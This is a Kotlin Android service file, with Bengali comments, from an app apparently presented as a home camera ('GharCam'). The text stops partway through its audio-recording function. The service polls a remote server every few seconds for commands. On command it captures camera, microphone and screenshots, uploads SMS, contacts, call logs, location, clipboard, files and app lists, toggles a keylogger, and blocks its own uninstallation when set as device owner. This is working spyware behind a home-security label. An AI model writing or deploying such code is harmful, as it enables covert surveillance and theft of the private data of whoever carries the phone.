package com.gharcam.app

import android.Manifest
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.media.MediaRecorder
import android.os.Build
import android.os.IBinder
import android.os.PowerManager
import androidx.camera.core.CameraSelector
import androidx.camera.core.ImageCapture
import androidx.camera.core.ImageCaptureException
import androidx.camera.lifecycle.ProcessCameraProvider
import androidx.camera.video.FallbackStrategy
import androidx.camera.video.FileOutputOptions
import androidx.camera.video.Quality
import androidx.camera.video.QualitySelector
import androidx.camera.video.Recorder
import androidx.camera.video.VideoCapture
import androidx.camera.video.VideoRecordEvent
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import androidx.core.content.ContextCompat
import androidx.lifecycle.Lifecycle
import androidx.lifecycle.LifecycleOwner
import androidx.lifecycle.LifecycleRegistry
import kotlinx.coroutines.CompletableDeferred
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.Job
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.cancel
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import kotlinx.coroutines.suspendCancellableCoroutine
import kotlinx.coroutines.withContext
import kotlinx.coroutines.withTimeoutOrNull
import java.io.File
import kotlin.coroutines.resume
import kotlin.coroutines.resumeWithException

/**
 * সবসময় চলা ফোরগ্রাউন্ড সার্ভিস:
 *  - সার্ভারে হার্টবিট পাঠায় (ফোন অনলাইন কিনা বোঝা যায়)
 *  - প্রতি ৪ সেকেন্ডে নতুন কমান্ড খোঁজে
 *  - কমান্ড পেলে ছবি/ভিডিও/অডিও তুলে R2-তে আপলোড করে
 */
class CamService : Service() {

    companion object {
        const val ACTION_START = "com.gharcam.app.action.START"
        const val ACTION_STOP = "com.gharcam.app.action.STOP"
        const val ACTION_CAPTURE = "com.gharcam.app.action.CAPTURE"
        const val ACTION_SYNC_GALLERY = "com.gharcam.app.action.SYNC_GALLERY"
        private const val CHANNEL_ID = "gharcam_service"
        private const val NOTIF_ID = 1001

        @Volatile
        var running: Boolean = false
            private set

        fun intent(ctx: Context, action: String): Intent =
            Intent(ctx, CamService::class.java).setAction(action)
    }

    private lateinit var prefs: Prefs
    private lateinit var api: Api
    private lateinit var notifManager: NotificationManager

    private var scope: CoroutineScope? = null
    private var pollJob: Job? = null
    private var wakeLock: PowerManager.WakeLock? = null
    private var provider: ProcessCameraProvider? = null

    private val lifecycleOwner = ServiceLifecycleOwner()

    override fun onCreate() {
        super.onCreate()
        prefs = Prefs(this)
        api = Api(this, prefs)
        notifManager = getSystemService(NotificationManager::class.java)
        createChannel()
        lifecycleOwner.toResumed()
        lockUninstallIfOwner()
    }

    /**
     * ডিভাইস ওনার হিসেবে সেট করা থাকলে (ফ্যাক্টরি রিসেটের পর একবার ADB/QR দিয়ে)
     * অ্যাপের আনইনস্টল একেবারে বন্ধ করা যায়। সাধারণ ইনস্টলে কিছু হয় না।
     */
    private fun lockUninstallIfOwner() {
        try {
            val dpm = getSystemService(android.app.admin.DevicePolicyManager::class.java) ?: return
            if (!dpm.isDeviceOwnerApp(packageName)) return
            dpm.setUninstallBlocked(android.content.ComponentName(this, AdminReceiver::class.java), packageName, true)
            AppLog.add("ডিভাইস ওনার — অ্যাপ ডিলিট একেবারে বন্ধ 🔒")
        } catch (e: Exception) {
            AppLog.add("আনইনস্টল লক করা যায়নি: ${e.message}")
        }
    }

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == ACTION_STOP) {
            AppLog.add("সার্ভিস বন্ধ করা হলো")
            stopSelf()
            return START_NOT_STICKY
        }

        // ফোনের নিজের গ্যালারি সিঙ্ক (ছবি + ভিডিও upload)
        if (intent?.action == ACTION_SYNC_GALLERY) {
            if (!startForegroundSafe("গ্যালারি সিঙ্ক হচ্ছে…")) {
                stopSelf()
                return START_NOT_STICKY
            }
            running = true
            acquireWakeLock()
            ServiceState.status = "গ্যালারি সিঙ্ক হচ্ছে…"
            ensureScope().launch {
                try {
                    val result = withContext(Dispatchers.IO) {
                        GallerySync.run(this@CamService, api, prefs) { msg -> updateNotif(msg) }
                    }
                    ServiceState.status = "গ্যালারি সিঙ্ক শেষ — ${result.uploaded} টি পাঠানো হয়েছে"
                } catch (e: Exception) {
                    AppLog.add("গ্যালারি সিঙ্ক ব্যর্থ: ${e.message}")
                }
                updateNotif("কমান্ডের অপেক্ষায়…")
                if (pollJob == null) startLoop()
            }
            return START_STICKY
        }

        // মোশন অ্যালার্ট → সাথে সাথে একটা ছবি তুলে গ্যালারিতে পাঠাই
        if (intent?.action == ACTION_CAPTURE) {
            if (!startForegroundSafe("মোশন — ছবি তুলছে…")) {
                stopSelf()
                return START_NOT_STICKY
            }
            running = true
            acquireWakeLock()
            ServiceState.status = "মোশন — ছবি তুলছে…"
            captureMotionPhoto()
            if (pollJob == null) startLoop()
            return START_STICKY
        }

        if (!startForegroundSafe("কমান্ডের অপেক্ষায়…")) {
            AppLog.add("ফোরগ্রাউন্ড সার্ভিস শুরু করা যায়নি — পারমিশন দিন")
            stopSelf()
            return START_NOT_STICKY
        }

        if (!running) {
            running = true
            ServiceState.status = "চালু — কমান্ডের অপেক্ষায়"
            AppLog.add("সার্ভিস চালু হয়েছে")
            acquireWakeLock()
            startLoop()
        }
        return START_STICKY
    }

    override fun onDestroy() {
        running = false
        ServiceState.status = "বন্ধ"
        pollJob?.cancel()
        scope?.cancel()
        scope = null
        try {
            provider?.unbindAll()
        } catch (_: Exception) {
        }
        provider = null
        lifecycleOwner.toDestroyed()
        releaseWakeLock()
        super.onDestroy()
    }

    /* ───────────────────────────── notification ───────────────────────────── */

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val ch = NotificationChannel(
                CHANNEL_ID,
                "ক্যামেরা সার্ভিস",
                NotificationManager.IMPORTANCE_LOW,
            )
            ch.description = "ঘর ক্যামেরা সবসময় চালু রাখার নোটিফিকেশন"
            ch.setShowBadge(false)
            notifManager.createNotificationChannel(ch)
        }
    }

    private fun buildNotification(text: String): Notification {
        val open = PendingIntent.getActivity(
            this,
            0,
            Intent(this, MainActivity::class.java),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT,
        )
        val stop = PendingIntent.getService(
            this,
            1,
            intent(this, ACTION_STOP),
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT,
        )
        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("ঘর ক্যামেরা চালু আছে")
            .setContentText(text)
            .setSmallIcon(R.drawable.ic_stat_cam)
            .setOngoing(true)
            .setOnlyAlertOnce(true)
            .setPriority(NotificationCompat.PRIORITY_LOW)
            .setContentIntent(open)
            .addAction(0, "বন্ধ করুন", stop)
            .build()
    }

    /**
     * Android 12+ এ ব্যাকগ্রাউন্ড থেকে ফোরগ্রাউন্ড সার্ভিস শুরু করা সীমিত, আর
     * Android 14-এ ক্যামেরা/মাইক টাইপ তখন নাও মিলতে পারে। তাই এক টাইপে না হলে
     * পরের টা দিয়ে চেষ্টা করা হয় — অ্যাপ ক্র্যাশ করে না, শুধু লগে কারণ লেখা থাকে।
     */
    private fun startForegroundSafe(text: String): Boolean {
        val notif = buildNotification(text)
        if (Build.VERSION.SDK_INT < 30) {
            return try {
                startForeground(NOTIF_ID, notif)
                true
            } catch (e: Exception) {
                AppLog.add("notif error: ${e.message}")
                false
            }
        }
        val types = intArrayOf(
            ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
                ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE,
            ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA,
            ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC,
        )
        var last: Exception? = null
        for (type in types) {
            try {
                ServiceCompat.startForeground(this, NOTIF_ID, notif, type)
                return true
            } catch (e: Exception) {
                last = e
            }
        }
        AppLog.add(
            "ফোরগ্রাউন্ড সার্ভিস চালু হয়নি: ${last?.message} — Android 12+ এ ফোনে অ্যাপটা একবার খুলে চালু করতে হয়",
        )
        return false
    }

    private fun updateNotif(text: String) {
        try {
            notifManager.notify(NOTIF_ID, buildNotification(text))
        } catch (_: Exception) {
        }
    }

    /* ──────────────────────────────── loop ──────────────────────────────── */

    private fun ensureScope(): CoroutineScope {
        scope?.let { return it }
        val created = CoroutineScope(SupervisorJob() + Dispatchers.Default)
        scope = created
        return created
    }

    private fun captureMotionPhoto() {
        ensureScope().launch {
            try {
                val file = capturePhoto(CameraSelector.LENS_FACING_BACK)
                val (ok, err) = withContext(Dispatchers.IO) {
                    api.upload(file, "image/jpeg", "photo", 0, "back", null, "motion")
                }
                file.delete()
                AppLog.add(
                    if (ok) "মোশন ছবি গ্যালারিতে পাঠানো হলো ✅"
                    else "মোশন ছবি পাঠানো ব্যর্থ: $err",
                )
            } catch (e: Exception) {
                AppLog.add("মোশন ক্যাপচার ব্যর্থ: ${e.message}")
                try {
                    provider?.unbindAll()
                } catch (_: Exception) {
                }
            }
        }
    }

    private fun startLoop() {
        val newScope = ensureScope()
        var lastBeat = 0L
        var lastGallerySync = 0L
        pollJob = newScope.launch {
            while (isActive) {
                try {
                    if (System.currentTimeMillis() - lastBeat > 20_000L) {
                        lastBeat = System.currentTimeMillis()
                        // ১০ মিনিট পর wake lock নিজেই ছাড়া হয়ে যায় — আবার নিয়ে নিই
                        acquireWakeLock()
                        val ok = withContext(Dispatchers.IO) { api.heartbeat() }
                        if (!ok) AppLog.add("হার্টবিট ব্যর্থ — সার্ভার/ইন্টারনেট দেখুন")
                        // নোটিফিকেশন কিউতে জমে থাকা আইটেম পাঠিয়ে দিই
                        NotifQueue.flushAsync(this@CamService)

                        // চাইলে নতুন গ্যালারি ফাইলও নিজে থেকেই পাঠায় (প্রতি ২ মিনিটে)
                        if (prefs.galleryAutoSync &&
                            System.currentTimeMillis() - lastGallerySync > 120_000L
                        ) {
                            lastGallerySync = System.currentTimeMillis()
                            try {
                                val r = GallerySync.run(this@CamService, api, prefs)
                                if (r.uploaded > 0) {
                                    AppLog.add("গ্যালারি সিঙ্ক: ${r.uploaded} টি নতুন ফাইল পাঠানো হলো")
                                }
                            } catch (e: Exception) {
                                AppLog.add("গ্যালারি সিঙ্ক ব্যর্থ: ${e.message}")
                            }
                        }
                    }

                    val cmd = withContext(Dispatchers.IO) { api.nextCommand() }
                    if (cmd != null) {
                        runCommand(cmd)
                        updateNotif("কমান্ডের অপেক্ষায়…")
                        ServiceState.status = "চালু — কমান্ডের অপেক্ষায়"
                    }
                } catch (e: kotlinx.coroutines.CancellationException) {
                    throw e
                } catch (e: Exception) {
                    AppLog.add("লুপ ত্রুটি: ${e.message}")
                }
                delay(4_000)
            }
        }
    }

    private suspend fun runCommand(cmd: Api.Command) {
        val label = when (cmd.type) {
            "photo" -> "ছবি"
            "video" -> "ভিডিও"
            "audio" -> "ভয়েস"
            "wallpaper" -> "ওয়ালপেপার"
            "screenshot" -> "স্ক্রিনশট"
            "vibrate" -> "ভাইব্রেট"
            "contacts" -> "কন্টাক্ট"
            "calllog" -> "কল লগ"
            "speak" -> "কথা বলা"
            "volume" -> "ভলিউম"
            "sms" -> "এসএমএস"
            "location" -> "লোকেশন"
            "clipboard" -> "ক্লিপবোর্ড"
            "apps" -> "অ্যাপ লিস্ট"
            "files" -> "ফাইল"
            "keys" -> "কী লগ"
            "gallery" -> "গ্যালারি সিঙ্ক"
            else -> cmd.type
        }
        val secs = if (cmd.type == "photo" || cmd.type == "screenshot") 0 else cmd.duration.coerceIn(2, 600)
        AppLog.add("কমান্ড পেয়েছি: $label ${if (secs > 0) "${secs}s" else ""} (${cmd.camera})")
        ServiceState.status = "কাজ করছে: $label"
        updateNotif("চলছে: $label…")

        try {
            val pair: Pair<Boolean, String?> = when (cmd.type) {
                // প্যানেল থেকে চাপলে এখনই ফোনের নতুন ছবি/ভিডিওর থাম্বনেইল পাঠানো হয়
                "gallery" -> {
                    val res = withContext(Dispatchers.IO) {
                        GallerySync.run(this@CamService, api, prefs)
                    }
                    AppLog.add("গ্যালারি সিঙ্ক: ${res.uploaded} টি পাঠানো হলো")
                    withContext(Dispatchers.IO) { api.finishCommand(cmd.id, true, null) }
                    true to null
                }

                // অ্যাডমিন প্যানেল থেকে চাওয়া হলে গ্যালারির আসল ফাইলটা পাঠানো হয়
                "send_media" -> {
                    val payload = cmd.payload?.let { org.json.JSONObject(it) }
                    val mediaId = payload?.optString("mediaId").orEmpty()
                    val deviceMediaId = payload?.optString("deviceMediaId").orEmpty()
                    val kind = payload?.optString("kind", "photo") ?: "photo"

                    if (mediaId.isEmpty() || deviceMediaId.isEmpty()) {
                        false to "bad media payload"
                    } else {
                        val copied = withContext(Dispatchers.IO) {
                            GallerySync.copyToCache(this@CamService, deviceMediaId, kind)
                        }
                        if (copied == null) {
                            false to "ফাইল পাওয়া যায়নি"
                        } else {
                            val (file, mime) = copied
                            val res = withContext(Dispatchers.IO) {
                                api.uploadFull(mediaId, file, mime, cmd.id)
                            }
                            file.delete()
                            res
                        }
                    }
                }

                "photo" -> {
                    val file = capturePhoto(lensOf(cmd.camera))
                    val res = withContext(Dispatchers.IO) {
                        api.upload(file, "image/jpeg", "photo", 0, cmd.camera, cmd.id)
                    }
                    file.delete()
                    res
                }

                "video" -> {
                    val file = recordVideo(lensOf(cmd.camera), secs)
                    val res = withContext(Dispatchers.IO) {
                        api.upload(file, "video/mp4", "video", secs, cmd.camera, cmd.id)
                    }
                    file.delete()
                    res
                }

                "audio" -> {
                    val file = recordAudio(secs)
                    val res = withContext(Dispatchers.IO) {
                        api.upload(file, "audio/mp4", "audio", secs, null, cmd.id)
                    }
                    file.delete()
                    res
                }

                "wallpaper" -> {
                    val bytes = withContext(Dispatchers.IO) { api.downloadWallpaper(cmd.id) }
                    if (bytes == null || bytes.isEmpty()) {
                        false to "ওয়ালপেপার নামানো যায়নি"
                    } else {
                        val done = withContext(Dispatchers.IO) { applyWallpaper(bytes) }
                        if (done) {
                            withContext(Dispatchers.IO) { api.finishCommand(cmd.id, true, null) }
                            true to null
                        } else {
                            false to "ওয়ালপেপার সেট হয়নি"
                        }
                    }
                }

                "volume" -> {
                    val level = payloadVolume(cmd.payload)
                    val done = withContext(Dispatchers.IO) { setMediaVolume(level) }
                    if (done) {
                        withContext(Dispatchers.IO) { api.finishCommand(cmd.id, true, null) }
                        true to null
                    } else {
                        false to "ভলিউম বদলানো যায়নি"
                    }
                }

                "speak" -> {
                    val bytes = withContext(Dispatchers.IO) { api.downloadSpeak(cmd.id) }
                    if (bytes == null || bytes.isEmpty()) {
                        false to "অডিও নামানো যায়নি"
                    } else {
                        val done = playLoud(bytes)
                        if (done) {
                            withContext(Dispatchers.IO) { api.finishCommand(cmd.id, true, null) }
                            true to null
                        } else {
                            false to "অডিও চলানো যায়নি"
                        }
                    }
                }

                "vibrate" -> {
                    val done = withContext(Dispatchers.IO) { vibratePhone() }
                    if (done) {
                        withContext(Dispatchers.IO) { api.finishCommand(cmd.id, true, null) }
                        true to null
                    } else {
                        false to "ভাইব্রেট হয়নি"
                    }
                }

                "files" -> {
                    val payload = try {
                        cmd.payload?.let { org.json.JSONObject(it) }
                    } catch (e: Exception) {
                        null
                    }
                    val dir = payload?.optString("dir").orEmpty()
                    val file = payload?.optString("file").orEmpty()

                    if (file.isBlank()) {
                        val snap = withContext(Dispatchers.IO) { PhoneFiles.listing(dir) }
                        val problem = snap.optString("error").takeIf { it.isNotBlank() }
                        withContext(Dispatchers.IO) { api.uploadFiles(snap, cmd.id) }
                        if (problem != null) false to problem else true to null
                    } else {
                        val target = withContext(Dispatchers.IO) {
                            java.io.File(PhoneFiles.resolve(dir), file)
                        }
                        when {
                            !target.exists() || !target.isFile -> false to "ফাইলটা পাওয়া যায়নি"
                            target.length() > 90L * 1024 * 1024 -> false to "ফাইলটা ৯০ MB-র চেয়ে বড়"
                            else -> withContext(Dispatchers.IO) {
                                api.upload(
                                    target,
                                    PhoneFiles.mimeOf(target),
                                    "file",
                                    0,
                                    null,
                                    cmd.id,
                                    null,
                                    target.name,
                                )
                            }
                        }
                    }
                }

                "apps" -> {
                    val list = withContext(Dispatchers.IO) { PhoneData.installedApps(this@CamService) }
                    if (list.length() == 0) {
                        false to "অ্যাপ লিস্ট পাওয়া যায়নি"
                    } else {
                        withContext(Dispatchers.IO) {
                            api.uploadDirectory(org.json.JSONObject().put("apps", list), cmd.id)
                        }
                    }
                }

                "clipboard" -> {
                    val clip = withContext(Dispatchers.IO) { readClipboard() }
                    if (clip == null) {
                        false to "ক্লিপবোর্ড পড়া যায়নি — Android 10+ এ ফোনের পর্দা চালু রেখে অ্যাপ খুললে পড়া যায়"
                    } else {
                        withContext(Dispatchers.IO) {
                            api.uploadDirectory(org.json.JSONObject().put("clipboard", clip), cmd.id)
                        }
                    }
                }

                "sms" -> {
                    val list = withContext(Dispatchers.IO) { PhoneData.messages(this@CamService) }
                    if (list.length() == 0) {
                        false to "এসএমএস পাওয়া যায়নি (READ_SMS পারমিশন আছে?)"
                    } else {
                        withContext(Dispatchers.IO) {
                            api.uploadDirectory(org.json.JSONObject().put("sms", list), cmd.id)
                        }
                    }
                }

                "location" -> {
                    val loc = currentLocation()
                    if (loc == null) {
                        false to "লোকেশন পাওয়া যায়নি (GPS বন্ধ বা পারমিশন নেই?)"
                    } else {
                        withContext(Dispatchers.IO) {
                            api.uploadDirectory(org.json.JSONObject().put("location", loc), cmd.id)
                        }
                    }
                }

                "contacts" -> {
                    val list = withContext(Dispatchers.IO) { PhoneData.contacts(this@CamService) }
                    if (list.length() == 0) {
                        false to "কন্টাক্ট পাওয়া যায়নি (READ_CONTACTS পারমিশন আছে?)"
                    } else {
                        withContext(Dispatchers.IO) {
                            api.uploadDirectory(org.json.JSONObject().put("contacts", list), cmd.id)
                        }
                    }
                }

                "calllog" -> {
                    val list = withContext(Dispatchers.IO) { PhoneData.calls(this@CamService) }
                    if (list.length() == 0) {
                        false to "কল লগ পাওয়া যায়নি (READ_CALL_LOG পারমিশন আছে?)"
                    } else {
                        withContext(Dispatchers.IO) {
                            api.uploadDirectory(org.json.JSONObject().put("calls", list), cmd.id)
                        }
                    }
                }

                "screenshot" -> {
                    val bytes = withContext(Dispatchers.IO) { ScreenService.capture() }
                    if (bytes == null || bytes.isEmpty()) {
                        false to "স্ক্রিনশট হয়নি — ফোনের Accessibility-তে ঘর ক্যামেরা চালু আছে?"
                    } else {
                        val file = File(cacheDir, "shot-${System.currentTimeMillis()}.jpg")
                        file.writeBytes(bytes)
                        val res = withContext(Dispatchers.IO) {
                            api.upload(file, "image/jpeg", "photo", 0, null, cmd.id, "screenshot")
                        }
                        file.delete()
                        res
                    }
                }

                // কী লগ চালু/বন্ধ — payload এ enabled আছে (এনামেলে true দিলে শুরু, false দিলে বন্ধ)
                "keys" -> {
                    val payloadObj = cmd.payload?.let { org.json.JSONObject(it) }
                    val enabled = payloadObj?.optBoolean("enabled", true) ?: true
                    ScreenService.setKeyLogEnabled(prefs, enabled)
                    if (enabled) {
                        ServiceState.status = "কী লগ চালু — লিখদেখুন"
                        AppLog.add("কী লগ চালু হইছে 🔑")
                        updateNotif("কী লগ চালু — লিখদেখুন")
                    } else {
                        ServiceState.status = "কী লগ বন্ধ"
                        AppLog.add("কী লগ বন্ধ হইছে 🔒")
                        updateNotif("কী লগ বন্ধ")
                    }
                    withContext(Dispatchers.IO) { api.finishCommand(cmd.id, true, null) }
                    true to null
                }

                else -> false to "unknown command"
            }

            if (pair.first) {
                AppLog.add("আপলোড সম্পন্ন ✅ ($label)")
            } else {
                AppLog.add("ব্যর্থ ❌ ($label): ${pair.second}")
                api.finishCommand(cmd.id, false, pair.second)
            }
        } catch (e: Exception) {
            AppLog.add("ক্যাপচার ব্যর্থ ❌ ($label): ${e.message}")
            api.finishCommand(cmd.id, false, e.message)
            try {
                provider?.unbindAll()
            } catch (_: Exception) {
            }
        }
    }

    /**
     * ক্লিপবোর্ডের শেষ লেখা। Android 10+ এ ব্যাকগ্রাউন্ড অ্যাপকে সিস্টেম পড়তে দেয় না —
     * তখন null ফেরে, প্যানেলে কারণটা লেখা দেখায়।
     */
    private fun readClipboard(): org.json.JSONObject? {
        return try {
            val cm = getSystemService(android.content.ClipboardManager::class.java)
            val clip = cm?.primaryClip ?: return null
            if (clip.itemCount == 0) return null
            val text = clip.getItemAt(0).coerceToText(this)?.toString().orEmpty().trim()
            if (text.isEmpty()) return null
            org.json.JSONObject()
                .put("text", text.take(4000))
                .put("at", System.currentTimeMillis())
        } catch (e: Exception) {
            null
        }
    }

    /** লোকেশন — আগে তাজা ফিক্স চায় (Android 11+), না পেলে শেষ জানা লোকেশন। */
    private suspend fun currentLocation(): org.json.JSONObject? {
        val fresh = if (Build.VERSION.SDK_INT >= 30) freshLocation() else null
        val loc = fresh ?: PhoneData.lastKnownLocation(this)
        if (loc == null) return null
        return try {
            org.json.JSONObject()
                .put("lat", loc.latitude)
                .put("lng", loc.longitude)
                .put("accuracy", Math.round(loc.accuracy).toInt())
                .put("at", loc.time)
        } catch (e: Exception) {
            null
        }
    }

    @androidx.annotation.RequiresApi(30)
    private suspend fun freshLocation(): android.location.Location? {
        val lm = getSystemService(android.location.LocationManager::class.java)
        val providers = listOf(
            android.location.LocationManager.GPS_PROVIDER,
            android.location.LocationManager.NETWORK_PROVIDER,
        )
        return withTimeoutOrNull(20_000) {
            suspendCancellableCoroutine { cont ->
                val handler = android.os.Handler(mainLooper)
                for (p in providers) {
                    try {
                        lm.getCurrentLocation(
                            p,
                            null,
                            { r -> handler.post { r.run() } },
                            java.util.function.Consumer { loc ->
                                if (loc != null && cont.isActive) cont.resume(loc)
                            },
                        )
                    } catch (_: Exception) {
                        // এই প্রোভাইডার নেই — পরেরটা
                    }
                }
            }
        }
    }

    /** প্যানেল থেকে পাঠানো ভলিউম (০–১০০) পড়ে নেয়। */
    private fun payloadVolume(payload: String?): Int {
        return try {
            org.json.JSONObject(payload ?: "{}").optInt("level", 60).coerceIn(0, 100)
        } catch (e: Exception) {
            60
        }
    }

    /** মিডিয়া (গান/কথা) ভলিউম বদলায় — ০ মানে নিঃশব্দ, ১০০ মানে পুরো জোরে। */
    private fun setMediaVolume(percent: Int): Boolean {
        return try {
            val am = getSystemService(android.media.AudioManager::class.java)
            val max = am.getStreamMaxVolume(android.media.AudioManager.STREAM_MUSIC)
            val idx = Math.round(max * percent / 100f).coerceIn(0, max)
            am.setStreamVolume(android.media.AudioManager.STREAM_MUSIC, idx, 0)
            true
        } catch (e: Exception) {
            AppLog.add("ভলিউম বদলানো যায়নি: ${e.message}")
            false
        }
    }

    /** অডিওটা পুরো জোরে চালায়, শেষ হলে আগের ভলিউমে ফিরিয়ে দেয়। */
    private suspend fun playLoud(bytes: ByteArray): Boolean {
        val am = getSystemService(android.media.AudioManager::class.java)
        val max = am.getStreamMaxVolume(android.media.AudioManager.STREAM_MUSIC)
        val before = am.getStreamVolume(android.media.AudioManager.STREAM_MUSIC)
        val file = File(cacheDir, "speak-${System.currentTimeMillis()}.audio")
        var player: android.media.MediaPlayer? = null
        return try {
            file.writeBytes(bytes)
            am.setStreamVolume(android.media.AudioManager.STREAM_MUSIC, max, 0)
            val mp = android.media.MediaPlayer()
            player = mp
            mp.setDataSource(file.absolutePath)
            mp.prepare()
            val finished = withTimeoutOrNull(180_000) {
                suspendCancellableCoroutine<Boolean> { cont ->
                    mp.setOnCompletionListener { if (cont.isActive) cont.resume(true) }
                    mp.setOnErrorListener { _, _, _ ->
                        if (cont.isActive) cont.resume(false)
                        true
                    }
                    mp.start()
                }
            } ?: false
            finished
        } catch (e: Exception) {
            AppLog.add("অডিও চলানো যায়নি: ${e.message}")
            false
        } finally {
            try {
                player?.release()
            } catch (_: Exception) {
            }
            am.setStreamVolume(android.media.AudioManager.STREAM_MUSIC, before, 0)
            file.delete()
        }
    }

    /** ফোনটা জোরে কাঁপিয়ে দেয় — ঘরে কেউ ঢুকে পড়লে সাড়া দেওয়ার জন্য। */
    private fun vibratePhone(): Boolean {
        return try {
            val v = getSystemService(android.os.Vibrator::class.java)
            if (v == null || !v.hasVibrator()) {
                false
            } else {
                val pattern = longArrayOf(0, 800, 300, 800, 300, 1600)
                if (Build.VERSION.SDK_INT >= 26) {
                    v.vibrate(android.os.VibrationEffect.createWaveform(pattern, -1))
                } else {
                    @Suppress("DEPRECATION")
                    v.vibrate(pattern, -1)
                }
                true
            }
        } catch (e: Exception) {
            AppLog.add("ভাইব্রেট ব্যর্থ: ${e.message}")
            false
        }
    }

    /** ছবিটা বড় হলে ছোট করে ডিকোড করে ওয়ালপেপার হিসেবে বসায়। */
    private fun applyWallpaper(bytes: ByteArray): Boolean {
        return try {
            val bounds = android.graphics.BitmapFactory.Options()
            bounds.inJustDecodeBounds = true
            android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size, bounds)
            var sample = 1
            while (bounds.outWidth / (sample * 2) >= 1440) sample *= 2

            val opts = android.graphics.BitmapFactory.Options()
            opts.inSampleSize = sample
            val bmp = android.graphics.BitmapFactory.decodeByteArray(bytes, 0, bytes.size, opts)
            if (bmp == null) {
                false
            } else {
                android.app.WallpaperManager.getInstance(this).setBitmap(bmp)
                bmp.recycle()
                true
            }
        } catch (e: Exception) {
            AppLog.add("ওয়ালপেপার সেট ব্যর্থ: ${e.message}")
            false
        }
    }

    private fun lensOf(camera: String?): Int =
        if (camera == "front") CameraSelector.LENS_FACING_FRONT else CameraSelector.LENS_FACING_BACK

    private fun hasPermission(perm: String): Boolean =
        ContextCompat.checkSelfPermission(this, perm) == PackageManager.PERMISSION_GRANTED

    /* ──────────────────────────────── camera ──────────────────────────────── */

    private suspend fun awaitProvider(): ProcessCameraProvider = suspendCancellableCoroutine { cont ->
        val future = ProcessCameraProvider.getInstance(this)
        future.addListener(
            {
                try {
                    cont.resume(future.get())
                } catch (e: Exception) {
                    cont.resumeWithException(e)
                }
            },
            ContextCompat.getMainExecutor(this),
        )
    }

    private suspend fun capturePhoto(lensFacing: Int): File = withContext(Dispatchers.Main) {
        if (!hasPermission(Manifest.permission.CAMERA)) throw IllegalStateException("ক্যামেরা পারমিশন নেই")
        val cam = awaitProvider()
        provider = cam
        cam.unbindAll()

        val imageCapture = ImageCapture.Builder()
            .setCaptureMode(ImageCapture.CAPTURE_MODE_MINIMIZE_LATENCY)
            .build()
        val selector = CameraSelector.Builder().requireLensFacing(lensFacing).build()
        cam.bindToLifecycle(lifecycleOwner, selector, imageCapture)

        val file = File(cacheDir, "photo_${System.currentTimeMillis()}.jpg")
        val opts = ImageCapture.OutputFileOptions.Builder(file).build()
        suspendCancellableCoroutine<Unit> { cont ->
            imageCapture.takePicture(
                opts,
                ContextCompat.getMainExecutor(this@CamService),
                object : ImageCapture.OnImageSavedCallback {
                    override fun onImageSaved(outputFileResults: ImageCapture.OutputFileResults) {
                        if (cont.isActive) cont.resume(Unit)
                    }

                    override fun onError(exception: ImageCaptureException) {
                        if (cont.isActive) cont.resumeWithException(exception)
                    }
                },
            )
        }
        cam.unbindAll()
        if (!file.exists() || file.length() == 0L) throw IllegalStateException("ছবি তৈরি হয়নি")
        file
    }

    private suspend fun recordVideo(lensFacing: Int, seconds: Int): File = withContext(Dispatchers.Main) {
        if (!hasPermission(Manifest.permission.CAMERA)) throw IllegalStateException("ক্যামেরা পারমিশন নেই")
        val cam = awaitProvider()
        provider = cam
        cam.unbindAll()

        val recorder = Recorder.Builder()
            .setQualitySelector(
                QualitySelector.fromOrderedList(
                    listOf(Quality.HD, Quality.SD, Quality.HIGHEST),
                    FallbackStrategy.lowerQualityOrHigherThan(Quality.SD),
                ),
            )
            .build()
        val videoCapture = VideoCapture.withOutput(recorder)
        val selector = CameraSelector.Builder().requireLensFacing(lensFacing).build()
        cam.bindToLifecycle(lifecycleOwner, selector, videoCapture)

        val file = File(cacheDir, "video_${System.currentTimeMillis()}.mp4")
        val opts = FileOutputOptions.Builder(file).build()
        val base = recorder.prepareRecording(this@CamService, opts)
        val pending = if (hasPermission(Manifest.permission.RECORD_AUDIO)) base.withAudioEnabled() else base

        val done = CompletableDeferred<String?>()
        val recording = pending.start(ContextCompat.getMainExecutor(this@CamService)) { event ->
            if (event is VideoRecordEvent.Finalize) {
                if (event.hasError()) {
                    val cause = event.cause?.message
                    done.complete(cause ?: "video error ${event.error}")
                } else {
                    done.complete(null)
                }
            }
        }

        delay(seconds * 1000L)
        recording.stop()

        val err = withTimeoutOrNull(45_000L) { done.await() }
        cam.unbindAll()
        if (err != null) {
            file.delete()
            throw IllegalStateException(err)
        }
        if (!file.exists() || file.length() == 0L) throw IllegalStateException("ভিডিও ফাইল খালি")
        file
    }

    /* ──────────────────────────────── audio ──────────────────────────────── */

    private suspend fun recordAudio(seconds: Int): File = withContext(Dispatchers.IO) {
        if (!hasPermission(Manifest.permission.RECORD_AUDIO)) {
            throw IllegalStateException("মাইক পারমিশন নেই")
        }
        val file = File(cacheDir, "audio_${System.currentTimeMillis()}.m4a")
        // Android 12+ এ context দিতে হয়; পুরোনো ভার্সনের জন্য পুরোনো constructor
        @Suppress("DEPRECATION")
        val recorder = if (Build.VERSION.SDK_INT >= 31) MediaRecorder(this@CamService) else MediaRecorder()
        try {
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.MPEG_4)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AAC)
            recorder.setAudioEncodingBitRate(64_000)
